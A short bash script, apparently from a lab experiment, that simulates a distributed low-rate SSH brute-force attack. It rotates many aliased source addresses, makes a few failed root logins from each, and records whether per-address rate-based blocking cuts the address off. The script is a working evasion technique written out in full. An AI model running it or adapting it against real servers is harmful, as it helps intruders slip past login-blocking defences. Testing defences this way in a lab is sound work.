#!/usr/bin/env bash
# Run on the ATTACKER (Kali, root) against YOUR OWN lab server only.
# Simulates a distributed / low-rate SSH attack: many source addresses, few attempts each, so no single
# address crosses the per-address threshold quickly (the weakness of rate-based blocking, Singh et al. NSDI'24).
# Usage: attack_distributed.sh <target-ip> <iface> <base-ip-prefix> <n-addresses> <attempts-each> [pause-s]
#   e.g. attack_distributed.sh 192.168.56.10 eth1 192.168.56 20 3 20     (uses .201 .. .220 as aliases)
set -u
T="${1:?target}"; IF="${2:?iface}"; PFX="${3:?prefix}"; N="${4:?count}"; K="${5:?attempts}"; PAUSE="${6:-10}"
OUT="distributed_$(date +%s).csv"; echo "src_ip,attempt,epoch,connect_after" > "$OUT"
for i in $(seq 1 "$N"); do ip addr add "$PFX.$((200 + i))/24" dev "$IF" 2>/dev/null; done
trap 'for i in $(seq 1 "$N"); do ip addr del "$PFX.$((200 + i))/24" dev "$IF" 2>/dev/null; done' EXIT
for k in $(seq 1 "$K"); do
  for i in $(seq 1 "$N"); do
    src="$PFX.$((200 + i))"
    sshpass -p wrongpass ssh -b "$src" -o StrictHostKeyChecking=no -o ConnectTimeout=3 "root@$T" true 2>/dev/null
    ok=$(timeout 2 bash -c "exec 3<>/dev/tcp/$T/22" 2>/dev/null && echo yes || echo no)   # still reachable from this address?
    echo "$src,$k,$(date +%s),$ok" >> "$OUT"
  done
  sleep "$PAUSE"
done
echo "saved $OUT (connect_after=no means that address was blocked)"
